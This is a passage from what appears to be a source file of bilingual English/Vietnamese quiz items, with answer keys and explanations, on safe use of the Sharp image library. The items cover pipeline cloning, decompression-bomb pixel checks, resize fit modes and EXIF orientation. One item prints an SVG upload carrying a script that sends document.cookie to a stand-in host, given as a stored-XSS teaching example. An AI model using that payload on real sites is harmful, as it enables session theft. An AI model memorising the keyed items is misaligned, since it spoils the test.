            'Cùng cơ chế với câu trước, nhìn từ phía lỗi. Constructor cất cái buffer và chuỗi cất các chỉ thị; không cái nào đọc một byte dữ liệu ảnh nào, nên không cái nào biết được buffer là rác. Đo trên sharp 0.35.4, thông báo từ chối đúng là <code>Input buffer contains unsupported image format</code>, và nó tới từ <code>toBuffer()</code>. Quy tắc dài đúng một dòng: hãy bọc cái <code>await</code>. Trong bộ tối ưu của kho, đó là lý do có đúng hai khối <code>try</code>, quanh <code>await pipeline.metadata()</code> và quanh <code>await pipeline.webp(...).toBuffer()</code> — hai chỗ duy nhất libvips hỏng được. Phương án 1 mô tả một hiểm hoạ có thật với những promise thả trôi thật sự, nhưng ở đây promise CÓ được await, nên một <code>try</code> quanh cái await đó bắt được nó bình thường. Phương án 3 và 4 bịa ra hành vi: không có việc thay bằng ảnh giữ chỗ, và <code>webp()</code> nối thêm vào danh sách chỉ thị chứ không dựng lại nó.',
          ),
        }),

        // q6 · đáp án 3
        mcq({
          prompt: B(
            'You need WebP and JPEG from one source. Someone measures the naive version and reports it "works":' +
              code("const p = sharp(photo).resize(800)\nconst a = await p.webp().toBuffer()   // → webp\nconst b = await p.jpeg().toBuffer()   // → jpeg") +
              'Given that the measurement is genuine, what is the correct conclusion?',
            'Bạn cần WebP và JPEG từ một nguồn. Có người đo phiên bản ngây thơ và báo rằng nó "chạy được":' +
              code("const p = sharp(photo).resize(800)\nconst a = await p.webp().toBuffer()   // → webp\nconst b = await p.jpeg().toBuffer()   // → jpeg") +
              'Cho rằng phép đo là thật, kết luận đúng là gì?',
          ),
          options: [
            B(
              'The result disproves the <code>clone()</code> rule — since both outputs come back in the right format, Sharp pipelines are immutable by design and calling <code>clone()</code> now just wastes an extra allocation per variant.',
              'Kết quả này bác bỏ lời khuyên dùng <code>clone()</code> — vì cả hai output đều ra đúng định dạng, pipeline của Sharp vốn bất biến theo thiết kế và gọi <code>clone()</code> bây giờ chỉ tốn thêm một lần cấp phát cho mỗi variant.',
            ),
            B(
              'The second call silently re-read the source bytes from disk, so it never shared state with the first pipeline; the only penalty is a duplicate decode, making <code>clone()</code> purely a speed tweak with no correctness role.',
              'Lời gọi thứ hai âm thầm đọc lại dữ liệu nguồn từ đĩa nên không hề dùng chung trạng thái với pipeline đầu; chi phí duy nhất là lượt giải mã lặp lại, khiến <code>clone()</code> thuần tuý là tối ưu tốc độ chứ không liên quan tính đúng đắn.',
            ),
            B(
              'It works only because <code>jpeg()</code> sorts after <code>webp()</code> alphabetically; reversing them would emit two WebP buffers, so just order format calls alphabetically.',
              'Nó chạy chỉ vì <code>jpeg()</code> đứng sau <code>webp()</code> theo bảng chữ cái; đảo lại sẽ ra hai buffer WebP, nên chỉ cần gọi các format theo thứ tự chữ cái.',
            ),
            B(
              'Every method mutates the same instance. It works here only because each <code>toBuffer()</code> snapshots options immediately; splitting branches or adding per-variant transforms leaks state — use <code>clone()</code>.',
              'Mọi method đều sửa cùng một instance. Nó chạy ở đây chỉ vì mỗi <code>toBuffer()</code> chụp tuỳ chọn ngay; tách nhánh hay thêm biến đổi riêng sẽ rò trạng thái — hãy dùng <code>clone()</code>.',
            ),
          ],
          correct: 3,
          explanation: EX(
            'The measurement is real: on sharp 0.35.4 the second <code>toBuffer()</code> did not throw, and the two buffers really were WebP and JPEG, because each <code>toBuffer()</code> snapshots the pipeline\'s current options when invoked. What still makes reusing <code>p</code> unsafe is that every transform and format method mutates the same instance in place. The moment you split the branches before outputting (<code>const w = p.webp(); const j = p.jpeg(); await Promise.all([w.toBuffer(), j.toBuffer()])</code> — both produce JPEG) or add a per-variant transform like <code>p.resize(400)</code> or <code>p.grayscale()</code>, the mutation leaks into the other output with no error anywhere. Calling <code>p.clone().webp()</code> and <code>p.clone().jpeg()</code> forks the instruction list while sharing the input, keeping every variant independent. Option 1 draws the wrong lesson from a narrow passing test. Option 2 invents a re-read from disk when the buffer is already in memory. Option 3 invents a bogus alphabetical rule.',
            'Phép đo là thật: trên sharp 0.35.4 lời gọi <code>toBuffer()</code> thứ hai không ném lỗi, và hai buffer đúng là WebP và JPEG, vì mỗi lần gọi <code>toBuffer()</code> sẽ chụp lại tập tuỳ chọn hiện tại của pipeline ngay tại thời điểm gọi. Điều khiến việc tái dùng <code>p</code> vẫn rủi ro là mọi method biến đổi và chọn định dạng đều sửa trực tiếp trên cùng một instance. Ngay khi bạn tách biến trước lúc xuất (<code>const w = p.webp(); const j = p.jpeg(); await Promise.all([w.toBuffer(), j.toBuffer()])</code> — cả hai đều ra JPEG) hoặc thêm một biến đổi riêng như <code>p.resize(400)</code> hay <code>p.grayscale()</code>, thay đổi đó sẽ rò sang output kia mà chẳng báo lỗi gì. Gọi <code>p.clone().webp()</code> và <code>p.clone().jpeg()</code> rẽ nhánh danh sách chỉ thị trong khi vẫn dùng chung dữ liệu đầu vào, giữ cho từng variant độc lập. Phương án 1 rút ra bài học sai từ một ca thử hẹp. Phương án 2 bịa ra lượt đọc lại từ đĩa khi buffer đã nằm sẵn trong RAM. Phương án 3 bịa ra quy tắc thứ tự bảng chữ cái không tồn tại.',
          ),
        }),

        // q7 · đáp án 2
        mcq({
          prompt: B(
            'Two timings on the same 776,180-byte PNG:' +
              code("metadata() trên bomb: 0.8 ms → 16000x16000 = 256 MP\ndecode đầy đủ:        200.4 ms") +
              'What design rule do these two numbers justify?',
            'Hai số đo trên cùng một file PNG 776.180 byte:' +
              code("metadata() trên bomb: 0.8 ms → 16000x16000 = 256 MP\ndecode đầy đủ:        200.4 ms") +
              'Hai con số này biện minh cho quy tắc thiết kế nào?',
          ),
          options: [
            B(
              'That PNG decoding is slow enough to convert every upload to JPEG on arrival, since JPEG headers parse faster and subsequent decodes drop into the 0.8 ms range regardless of image resolution.',
              'Rằng giải mã PNG chậm tới mức nên chuyển mọi bản upload sang JPEG ngay khi tới, vì header JPEG phân giải nhanh hơn và các lượt giải mã về sau tụt xuống khoảng 0,8 ms bất kể độ phân giải ảnh.',
            ),
            B(
              'That the 0.8 ms figure is a warm-cache artifact and the real gate must still be the file\'s byte size, because byte length is the only metric you can enforce before making any native libvips call.',
              'Rằng con số 0,8 ms là hiệu ứng cache nóng và chốt chặn thật vẫn phải là kích thước byte của file, vì độ dài byte là chỉ số duy nhất bạn kiểm được trước khi gọi bất kỳ hàm native nào của libvips.',
            ),
            B(
              'Run <code>metadata()</code> first as a cheap header-only gate (~1/250th of a decode) to check <code>width</code> and <code>height</code>, rejecting huge pixel counts in under a millisecond before decoding.',
              'Chạy <code>metadata()</code> trước làm cổng kiểm header siêu rẻ (~1/250 một lượt giải mã) để đọc <code>width</code> và <code>height</code>, chặn sớm ảnh quá nhiều pixel trong chưa tới 1 ms trước khi giải mã.',
            ),
            B(
              'Call <code>metadata()</code> twice — once before decoding to estimate cost and once after on the output — because the initial header read cannot see the real dimensions of a compressed PNG until decode.',
              'Gọi <code>metadata()</code> hai lần — một lần trước giải mã để ước lượng chi phí và một lần sau trên output — vì lượt đọc header ban đầu không thấy được kích thước thật của một file PNG nén cho tới khi giải mã.',
            ),
          ],
          correct: 2,
          explanation: EX(
            'The ratio is the whole argument. <code>metadata()</code> reads a header: 0.8 ms on the 256-megapixel file, and 0.4 ms on the ordinary 12-megapixel photo. A full decode of the same file took 200.4 ms and pushed RSS from 82 MB to 196 MB. So ordering your guards cheapest-first is not a style preference — it is a 250× difference in what a bad upload costs you. Header check first, decode only after it passes. Option 1 gets the causality backwards: the cost is the 256 million pixels, not the PNG format, and re-encoding to JPEG means decoding first, which is the expensive step you were trying to avoid. Option 2 is the exact hole the file exploits — 776 KB is a perfectly ordinary size, and every byte-based limit in the stack waves it through. Option 4 confuses two different reasons to read metadata: the pre-decode read is a gate, and the post-encode <code>info</code> is what you store as the file\'s true shape; neither corrects the other.',
            'Cái tỉ số chính là toàn bộ lập luận. <code>metadata()</code> đọc header: 0,8 ms trên file 256 megapixel, và 0,4 ms trên tấm ảnh 12 megapixel thông thường. Một lượt giải mã đầy đủ cùng file đó mất 200,4 ms và đẩy RSS từ 82 MB lên 196 MB. Nên việc xếp các chốt chặn theo thứ tự rẻ-trước không phải sở thích văn phong — nó là khác biệt 250 lần trong cái giá mà một bản upload xấu bắt bạn trả. Kiểm header trước, chỉ giải mã sau khi nó qua. Phương án 1 lộn ngược nhân quả: chi phí nằm ở 256 triệu pixel, không nằm ở định dạng PNG, và encode lại sang JPEG nghĩa là phải giải mã trước, đúng cái bước đắt đỏ mà bạn đang muốn né. Phương án 2 chính là lỗ hổng mà file này khai thác — 776 KB là một kích thước hoàn toàn bình thường, và mọi giới hạn dựa trên byte trong stack đều cho nó đi qua. Phương án 4 lẫn lộn hai lý do khác nhau để đọc metadata: lượt đọc trước giải mã là một cái cổng, còn <code>info</code> sau khi encode là thứ bạn LƯU lại làm hình dạng thật của file; không cái nào chỉnh cái nào.',
          ),
        }),

        // q8 · đáp án 0
        mcq({
          prompt: B(
            'Measured on a synthetic upload: a 776,180-byte flat-colour PNG, processed with the default options, moved RSS from 82 MB to 196 MB and took 208 ms. A genuine 7,857,079-byte photo — ten times the bytes — moved RSS by 4 MB and took 70 ms. Which check separates them?',
            'Đo trên một bản upload tổng hợp: một PNG một màu 776.180 byte, xử lý với tuỳ chọn mặc định, đẩy RSS từ 82 MB lên 196 MB và mất 208 ms. Một tấm ảnh thật 7.857.079 byte — gấp mười lần số byte — chỉ đẩy RSS thêm 4 MB và mất 70 ms. Phép kiểm nào tách được hai cái đó?',
          ),
          options: [
            B(
              'Checking <code>metadata().width × metadata().height</code> against a pixel budget. A 16000×16000 flat PNG (256 MP) passes byte-size, MIME, and magic-byte checks honestly, because pixels — not bytes — drive decode RAM.',
              'Kiểm <code>metadata().width × metadata().height</code> theo ngân sách pixel. Ảnh PNG phẳng 16000×16000 (256 MP) qua hết chốt dung lượng, MIME và magic byte vì số pixel mới quyết định RAM giải mã.',
            ),
            B(
              'A compression-ratio check that rejects any upload whose uncompressed size divided by file bytes exceeds 50, because that ratio separates natural photos from crafted files without needing to parse image headers.',
              'Một phép kiểm tỉ lệ nén loại mọi bản upload có kích thước chưa nén chia cho số byte lưu trữ vượt quá 50, vì tỉ lệ đó tách ảnh chụp tự nhiên khỏi file dàn dựng mà không cần phải phân giải header ảnh.',
            ),
            B(
              'A stricter MIME allowlist accepting only <code>image/jpeg</code> and <code>image/webp</code>. Because decompression bombs rely exclusively on PNG\'s lossless deflate compression, blocking PNG closes the entire attack class.',
              'Một danh sách MIME cho phép chặt hơn, chỉ nhận <code>image/jpeg</code> và <code>image/webp</code>. Vì bom giải nén chỉ dựa vào nén deflate không mất dữ liệu của PNG, chặn PNG sẽ đóng kín cả lớp tấn công này.',
            ),
            B(
              'A per-request memory watchdog polling <code>process.memoryUsage().rss</code> during decode and aborting once RSS crosses a threshold, since only a runtime measurement catches files whose headers understate real memory cost.',
              'Một bộ canh bộ nhớ theo từng request lấy mẫu <code>process.memoryUsage().rss</code> trong lúc giải mã rồi huỷ ngang khi vượt ngưỡng, vì chỉ phép đo lúc chạy mới bắt được file có header khai thấp hơn chi phí RAM thật.',
            ),
          ],
          correct: 0,
          explanation: EX(
            'Both files were generated for this exam and both are genuine images. The bomb is 16000×16000 of solid white; PNG compresses that to 776,180 bytes, which is smaller than the real photo by a factor of ten and passes every byte-shaped check. Decoding it cost 208 ms and 114 MB of RSS against the photo\'s 70 ms and 4 MB. Only the header dimensions see it coming, and reading them costs 0.8 ms. Option 2 sounds principled but you cannot compute an uncompressed size without the dimensions, so it collapses into the pixel check with extra steps — and a legitimate flat-background product shot has a huge ratio too. Option 3 does not remove the class: WebP lossless and animated formats reach the same place, and dropping PNG breaks screenshots and transparency, which is most of what a product needs PNG for. Option 4 acts after the cost has already been paid, cannot unwind a libvips allocation mid-decode, and does nothing about the concurrency case where eight such requests arrive together.',
            'Cả hai file đều được sinh ra cho đề này và cả hai đều là ảnh thật. Quả bom là 16000×16000 màu trắng đặc; PNG nén nó xuống 776.180 byte, nhỏ hơn tấm ảnh thật mười lần và qua được mọi phép kiểm hình dạng byte. Giải mã nó tốn 208 ms và 114 MB RSS, so với 70 ms và 4 MB của tấm ảnh. Chỉ kích thước trong header mới thấy nó tới, và đọc chúng tốn 0,8 ms. Phương án 2 nghe có nguyên tắc nhưng bạn không tính được kích thước chưa nén nếu không có kích thước ảnh, nên nó sụp về đúng phép kiểm pixel kèm mấy bước thừa — và một ảnh sản phẩm nền phẳng hợp lệ cũng có tỉ lệ khổng lồ. Phương án 3 không xoá được cả lớp tấn công: WebP không mất dữ liệu và các định dạng ảnh động cũng tới được chỗ đó, còn bỏ PNG thì hỏng ảnh chụp màn hình và ảnh trong suốt, vốn là phần lớn lý do một sản phẩm cần PNG. Phương án 4 hành động sau khi chi phí đã trả xong, không tháo lui được một lần cấp phát của libvips giữa lúc giải mã, và không làm gì được với tình huống tám request loại đó ập tới cùng lúc.',
          ),
        }),

        // q9 · đáp án 2
        mcq({
          prompt: B(
            'The same 4032×3024 source was run through <code>resize(800, 800, { fit })</code> five times and the output dimensions recorded:' +
              code("fit='cover'        → 800x800\nfit='contain'      → 800x800\nfit='fill'         → 800x800\nfit='inside'       → 800x600\nfit='outside'      → 1067x800") +
              'A product slot needs "never larger than 800 in either dimension, never cropped, never letterboxed". Which fit, and what does the default do instead?',
            'Cùng một nguồn 4032×3024 được chạy qua <code>resize(800, 800, { fit })</code> năm lần và kích thước output được ghi lại:' +
              code("fit='cover'        → 800x800\nfit='contain'      → 800x800\nfit='fill'         → 800x800\nfit='inside'       → 800x600\nfit='outside'      → 1067x800") +
              'Một ô sản phẩm cần "không bao giờ lớn hơn 800 ở cả hai chiều, không cắt, không viền đen". Chọn fit nào, và mặc định làm gì thay vào đó?',
          ),
          options: [
            B(
              '<code>contain</code>, since it guarantees both dimensions fit inside 800×800 and pads with transparent pixels by default so no borders appear; the default <code>fill</code> would stretch the image into a distorted square.',
              '<code>contain</code>, vì nó bảo đảm cả hai chiều nằm gọn trong 800×800 và mặc định đệm bằng pixel trong suốt nên không thấy viền; còn mặc định <code>fill</code> sẽ kéo giãn tấm ảnh thành hình vuông bị méo.',
            ),
            B(
              '<code>outside</code>, since it stops scaling as soon as one side hits 800 to keep the output bounded; the <code>1067</code> shown in the table is the uncropped source width reported for reference rather than the actual output.',
              '<code>outside</code>, vì nó dừng thu nhỏ ngay khi một cạnh chạm 800 để giữ output trong giới hạn; con số <code>1067</code> trong bảng là chiều rộng nguồn chưa cắt được báo để tham chiếu chứ không phải kích thước đầu ra.',
            ),
            B(
              '<code>inside</code> — the only mode that keeps both sides at or under 800 without cropping or padding (giving 800×600 here). The default is <code>cover</code>, which fills 800×800 and silently crops off the overflow.',
              '<code>inside</code> — mode duy nhất giữ cả hai chiều không vượt 800 mà không cắt hay đệm (ở đây ra 800×600). Mặc định là <code>cover</code>, lấp đầy hộp 800×800 rồi âm thầm cắt bỏ phần thừa.',
            ),
            B(
              '<code>fill</code> combined with <code>withoutEnlargement</code> so it cannot stretch upward, keeping both sides within 800 without cropping; Sharp\'s default without a <code>fit</code> option is <code>inside</code>.',
              '<code>fill</code> kết hợp <code>withoutEnlargement</code> để không kéo giãn lên được, giữ cả hai chiều trong mức 800 mà không cắt; còn mặc định của Sharp khi không truyền <code>fit</code> là <code>inside</code>.',
            ),
          ],
          correct: 2,
          explanation: EX(
            'Read the measurement column: three modes return exactly 800×800 and two do not, and that split is the whole answer. <code>cover</code> (the default), <code>contain</code> and <code>fill</code> all guarantee the requested box — by cropping, by padding and by stretching respectively. <code>inside</code> and <code>outside</code> guarantee a <em>bound</em> instead and let the output size vary: <code>inside</code> fits within the box (800×600 from a 4:3 source), <code>outside</code> covers it (1067×800, which is genuinely larger than the box on one axis). "Never larger, never cropped, never letterboxed" is the definition of <code>inside</code>. Option 1 picks the padding mode, which letterboxes — and Sharp\'s default pad is opaque black unless you pass <code>background</code>. Option 2 misreads the table: 1067×800 is the output, and it exceeds the box, which is what <code>outside</code> is for. Option 4 gets both defaults wrong; the default is <code>cover</code>, and a width-only call preserves aspect because there is no second constraint to conflict with, not because of a fit mode.',
            'Hãy đọc cột số đo: ba mode trả về đúng 800×800 và hai mode thì không, và chính sự tách đôi đó là toàn bộ câu trả lời. <code>cover</code> (mặc định), <code>contain</code> và <code>fill</code> đều bảo đảm đúng cái hộp đã yêu cầu — lần lượt bằng cách cắt, đệm và kéo giãn. <code>inside</code> và <code>outside</code> thì bảo đảm một CẬN thay vì vậy và để kích thước output thay đổi: <code>inside</code> lọt vào trong hộp (800×600 từ nguồn 4:3), <code>outside</code> phủ kín hộp (1067×800, và con số đó thật sự lớn hơn hộp ở một trục). "Không bao giờ lớn hơn, không cắt, không viền" đúng là định nghĩa của <code>inside</code>. Phương án 1 chọn mode đệm, tức là có viền — và phần đệm mặc định của Sharp là màu đen đục nếu bạn không truyền <code>background</code>. Phương án 2 đọc sai bảng: 1067×800 chính là output, và nó vượt hộp, đó đúng là công dụng của <code>outside</code>. Phương án 4 sai cả hai mặc định; mặc định là <code>cover</code>, và một lời gọi chỉ-theo-width giữ được tỉ lệ vì không có ràng buộc thứ hai để xung đột, chứ không phải vì một fit mode nào.',
          ),
        }),

        // q10 · đáp án 0
        mcq({
          prompt: B(
            'A 400×400 PNG avatar was run through <code>.resize({ width: 1200 })</code> with and without one flag:' +
              code("KHÔNG cờ  → 1200x1200, 95420 B\nCÓ cờ     → 400x400,  29548 B") +
              'Which flag, and why is filtering the size list against <code>metadata().width</code> still needed on top of it?',
            'Một avatar PNG 400×400 được chạy qua <code>.resize({ width: 1200 })</code> có và không có một cái cờ:' +
              code("KHÔNG cờ  → 1200x1200, 95420 B\nCÓ cờ     → 400x400,  29548 B") +
              'Cờ nào, và vì sao vẫn cần lọc danh sách kích thước theo <code>metadata().width</code> bên cạnh nó?',
          ),
          options: [
            B(
              '<code>withoutEnlargement: true</code> prevents the 3× upscale blur and 3.2× file bloat, while filtering the size list against <code>metadata().width</code> stops the pipeline from encoding and storing redundant variants at all.',
              '<code>withoutEnlargement: true</code> chặn phóng to 3× gây mờ và phình 3,2 lần, còn lọc danh sách cỡ theo <code>metadata().width</code> ngăn pipeline sinh và lưu các variant thừa ngay từ đầu.',
            ),
            B(
              '<code>fit: \'inside\'</code> stops Sharp from stretching a single-width resize up to the target box; filtering the size list afterward only saves a few metadata lookups.',
              '<code>fit: \'inside\'</code> chặn Sharp kéo giãn lệnh resize một chiều lên bằng đích; lọc danh sách kích thước sau đó chỉ bớt vài lượt đọc metadata.',
            ),
            B(
              '<code>kernel: \'nearest\'</code> avoids the softening caused by the default <code>lanczos3</code> kernel during upscaling, and filtering the size list then skips running the slower kernel whenever the source is already small.',
              '<code>kernel: \'nearest\'</code> tránh hiện tượng mềm ảnh do kernel mặc định <code>lanczos3</code> gây ra khi phóng to, còn lọc danh sách kích thước giúp bỏ qua kernel chậm đó mỗi khi nguồn vốn đã nhỏ.',
            ),
            B(
              '<code>failOn: \'none\'</code> instructs libvips to leave the image untouched instead of resampling when the target exceeds the source, and the size-list filter is a backup check meant specifically for animated inputs.',
              '<code>failOn: \'none\'</code> báo libvips giữ nguyên ảnh thay vì lấy mẫu lại khi đích lớn hơn nguồn, còn bộ lọc danh sách kích thước là bước kiểm dự phòng dành riêng cho các đầu vào ảnh động.',
            ),
          ],
          correct: 0,
          explanation: EX(
            'Measured: 1200×1200 at 95,420 bytes against 400×400 at 29,548 bytes — 3.2× the storage for an image that now looks worse, because every interpolation kernel is guessing at detail that was never captured. <code>withoutEnlargement: true</code> makes the resize a no-op when the source is already smaller than the target. The second half of the answer is the part people skip: the flag prevents the blur but the pipeline still ran and still produced a file. In a multi-variant pipeline you filter <code>SIZES</code> against <code>metadata().width</code> <em>before</em> the loop, so a 600 px source produces only the 400 px variant and the 800 and 1600 rungs are never encoded, never stored and never served. One guard fixes quality; the other fixes cost. Option 2 misstates the default — a width-only resize preserves aspect ratio, it does not stretch. Option 3 changes the interpolation but still upscales, so you get hard-edged, blocky invented pixels instead of soft ones. Option 4 is unrelated: <code>failOn</code> controls how tolerant libvips is of corrupt input.',
            'Đo thật: 1200×1200 ở 95.420 byte so với 400×400 ở 29.548 byte — gấp 3,2 lần dung lượng cho một tấm ảnh giờ trông tệ hơn, vì mọi kernel nội suy đều đang đoán phần chi tiết chưa từng được ghi. <code>withoutEnlargement: true</code> làm cho bước resize thành vô tác dụng khi nguồn vốn đã nhỏ hơn đích. Nửa sau của câu trả lời là phần người ta hay bỏ qua: cái cờ ngăn được độ mờ nhưng pipeline vẫn chạy và vẫn sinh ra một file. Trong một pipeline nhiều variant, bạn lọc <code>SIZES</code> theo <code>metadata().width</code> TRƯỚC vòng lặp, để một nguồn 600 px chỉ sinh ra variant 400 px còn hai bậc 800 và 1600 không bao giờ được encode, không bao giờ được lưu và không bao giờ được phục vụ. Một chốt chặn vá chất lượng; cái kia vá chi phí. Phương án 2 nói sai mặc định — một lượt resize chỉ theo width giữ nguyên tỉ lệ chứ không kéo giãn. Phương án 3 đổi cách nội suy nhưng vẫn phóng to, nên bạn được những pixel bịa ra sắc cạnh và vuông vức thay vì mềm nhoè. Phương án 4 không liên quan: <code>failOn</code> điều khiển mức độ khoan dung của libvips với đầu vào hỏng.',
          ),
        }),

        // q11 · đáp án 3
        mcq({
          prompt: B(
            'Four copies of one photo, differing only in their EXIF Orientation tag, were read with <code>metadata()</code>:' +
              code("orient-1.jpg → orientation=1 width=4032 height=3024 | autoOrient={\"width\":4032,\"height\":3024}\norient-3.jpg → orientation=3 width=4032 height=3024 | autoOrient={\"width\":4032,\"height\":3024}\norient-6.jpg → orientation=6 width=4032 height=3024 | autoOrient={\"width\":3024,\"height\":4032}\norient-8.jpg → orientation=8 width=4032 height=3024 | autoOrient={\"width\":3024,\"height\":4032}") +
              'Your DB column <code>imageWidth</code> is filled from <code>metadata().width</code>. What is broken, and what fixes it?',
            'Bốn bản sao của một tấm ảnh, chỉ khác nhau ở thẻ EXIF Orientation, được đọc bằng <code>metadata()</code>:' +
              code("orient-1.jpg → orientation=1 width=4032 height=3024 | autoOrient={\"width\":4032,\"height\":3024}\norient-3.jpg → orientation=3 width=4032 height=3024 | autoOrient={\"width\":4032,\"height\":3024}\norient-6.jpg → orientation=6 width=4032 height=3024 | autoOrient={\"width\":3024,\"height\":4032}\norient-8.jpg → orientation=8 width=4032 height=3024 | autoOrient={\"width\":3024,\"height\":4032}") +
              'Cột DB <code>imageWidth</code> của bạn được điền từ <code>metadata().width</code>. Cái gì hỏng, và vá thế nào?',
          ),
          options: [
            B(
              'Nothing is broken — all four report 4032, so the column stays consistent across formats. Rotation is purely a CSS rendering concern via <code>image-orientation</code>, so storing the raw coded pixel width is the right format-independent choice.',
              'Không có gì hỏng — cả bốn đều báo 4032 nên cột kích thước nhất quán giữa các định dạng. Xoay ảnh chỉ là việc hiển thị ở CSS qua <code>image-orientation</code>, nên lưu chiều rộng pixel gốc mới là lựa chọn chuẩn và độc lập định dạng.',
            ),
            B(
              'Orientations 3 and 6 are 180° flips where the axes stay put while pixel rows are inverted, so <code>width</code> is fine and <code>{ failOn: \'none\' }</code> fixes row order.',
              'Orientation 3 và 6 đều là phép lật 180° giữ nguyên trục và chỉ đảo hàng pixel, nên <code>width</code> vẫn đúng và <code>{ failOn: \'none\' }</code> sửa được thứ tự hàng.',
            ),
            B(
              'Stripping the tag is the only issue: preserving EXIF with <code>.withMetadata()</code> is the complete fix, because keeping the orientation tag makes every browser and downstream tool display the image upright without touching pixels.',
              'Mất thẻ EXIF mới là vấn đề duy nhất: giữ thẻ lại bằng <code>.withMetadata()</code> là cách vá trọn vẹn, vì giữ nguyên thẻ orientation giúp mọi trình duyệt và công cụ phía sau dựng ảnh đúng chiều mà không cần đụng tới pixel.',
            ),
            B(
              'Orientations 6 and 8 rotate 90°, so portrait photos with those tags get landscape dimensions in the UI. Call <code>.rotate()</code> with no arguments to bake rotation into pixels, then store output <code>info</code> (or <code>metadata().autoOrient</code>).',
              'Orientation 6 và 8 xoay 90°, nên các ảnh dọc mang hai thẻ này bị lưu thành tỉ lệ ngang trên giao diện. Gọi <code>.rotate()</code> không tham số để xoay thẳng pixel rồi lưu từ <code>info</code> đầu ra (hoặc <code>metadata().autoOrient</code>).',
            ),
          ],
          correct: 3,
          explanation: EX(
            'Read the two columns against each other. <code>width</code>/<code>height</code> describe the pixels as stored and are 4032×3024 for all four files. <code>autoOrient</code> describes how the file <em>displays</em>, and it swaps only for orientations 6 and 8 — the two 90° cases. Orientation 3 is a 180° turn, which keeps the axes. So filling a dimensions column from <code>metadata().width</code> gives every portrait photo a landscape aspect ratio: broken grid layout, wrong-shaped blur placeholder, and a bug nobody can reproduce on their own landscape test images. The fix has two halves. Apply the rotation to the pixels with argument-less <code>.rotate()</code> — which reads each file\'s own tag and is a no-op for orientation 1 — and store the dimensions from the output <code>info</code>, which is post-rotation and post-resize by construction. Option 1 relies on a rendering hint that your re-encode is about to discard. Option 2 has the pairs backwards. Option 3 is the trap the lesson names: preserved orientation is unreliable across WebP/AVIF viewers, any later re-encode drops it again, and keeping EXIF also ships the uploader\'s GPS coordinates.',
            'Hãy đọc hai cột đối chiếu nhau. <code>width</code>/<code>height</code> mô tả pixel như đã lưu và là 4032×3024 với cả bốn file. <code>autoOrient</code> mô tả cách file HIỂN THỊ, và nó chỉ đảo trục ở orientation 6 và 8 — hai trường hợp xoay 90°. Orientation 3 là xoay 180°, vốn giữ nguyên hai trục. Nên điền một cột kích thước từ <code>metadata().width</code> là gán cho mọi ảnh dọc một tỉ lệ ngang: bố cục lưới vỡ, ảnh mờ giữ chỗ sai hình dạng, và một bug mà không ai tái hiện được trên chính những ảnh ngang họ dùng để thử. Cách vá có hai nửa. Áp phép xoay vào pixel bằng <code>.rotate()</code> không tham số — nó đọc thẻ riêng của từng file và là vô tác dụng với orientation 1 — rồi lưu kích thước từ <code>info</code> của output, vốn theo cấu tạo đã là sau-xoay và sau-resize. Phương án 1 dựa vào một gợi ý dựng hình mà chính lượt re-encode của bạn sắp vứt đi. Phương án 2 lộn cặp. Phương án 3 đúng là cái bẫy mà bài học đã nêu: thẻ orientation được giữ lại thì không đáng tin qua các trình xem WebP/AVIF, mọi lượt re-encode về sau lại làm rơi nó, và giữ EXIF còn kèm luôn toạ độ GPS của người upload.',
          ),
        }),

        /* ── Chương 2 — Sharp trong production (6 câu) ────────────────────── */

        // q12 · đáp án 1
        mcq({
          prompt: B(
            'This file was fed to Sharp and it read it happily:' +
              code("<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"100\" height=\"100\">\n  <circle cx=\"50\" cy=\"50\" r=\"40\" fill=\"blue\"/>\n  <script>fetch('https://x/?c='+document.cookie)</script>\n</svg>\n\nmetadata() → {\"format\":\"svg\",\"width\":100,\"height\":100,\"density\":72}") +
              'Your app only ever renders user images inside <code>&lt;img src&gt;</code>, where SVG scripts do not run. Is accepting it safe?',
            'File này được đưa cho Sharp và nó đọc ngon lành:' +
              code("<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"100\" height=\"100\">\n  <circle cx=\"50\" cy=\"50\" r=\"40\" fill=\"blue\"/>\n  <script>fetch('https://x/?c='+document.cookie)</script>\n</svg>\n\nmetadata() → {\"format\":\"svg\",\"width\":100,\"height\":100,\"density\":72}") +
              'App của bạn chỉ dựng ảnh người dùng bên trong <code>&lt;img src&gt;</code>, nơi script SVG không chạy. Nhận nó có an toàn không?',
          ),
          options: [
            B(
              'Yes. By HTML spec, <code>&lt;img&gt;</code> disables scripting inside SVG, and because your app never uses <code>&lt;object&gt;</code> or <code>&lt;iframe&gt;</code>, the script cannot run on your origin.',
              'Có. Theo chuẩn HTML, thẻ <code>&lt;img&gt;</code> tắt script trong SVG, và vì app không dùng <code>&lt;object&gt;</code> hay <code>&lt;iframe&gt;</code>, script không thể chạy trên origin của bạn.',
            ),
            B(
              'No — an attacker can send victims the direct CDN URL, where opening the <code>.svg</code> executes script on your media origin. Block SVG via both MIME and filename extension with OR, since the client controls both.',
              'Không — kẻ tấn công có thể gửi thẳng URL CDN để nạn nhân mở trực tiếp file <code>.svg</code> và chạy script trên origin media. Chặn SVG ở cả MIME lẫn đuôi tên file bằng OR vì client kiểm soát cả hai.',
            ),
            B(
              'Yes, as long as you confirm the uploaded MIME type genuinely matches <code>image/svg+xml</code> before storing. Stored XSS occurs only when a file\'s declared MIME disagrees with its magic bytes, so matching types prevent abuse.',
              'Có, miễn là bạn xác nhận MIME type khai báo khớp thật sự với <code>image/svg+xml</code> trước khi lưu. Lỗ hổng stored XSS chỉ xảy ra khi MIME khai báo lệch với magic byte của file, nên kiểm khớp loại sẽ chặn được khai thác.',
            ),
            B(
              'Yes, because Sharp parsed it cleanly — anything libvips can read has already passed through its built-in XML sanitizer, which strips <code>&lt;script&gt;</code> tags and external entity references from the buffer before storage.',
              'Có, vì Sharp đã đọc được file ngon lành — mọi tài liệu libvips phân giải được đều đã đi qua bộ làm sạch XML tích hợp, vốn tự động gỡ thẻ <code>&lt;script&gt;</code> và các tham chiếu thực thể ngoài khỏi buffer trước khi lưu.',
            ),
          ],
          correct: 1,
          explanation: EX(
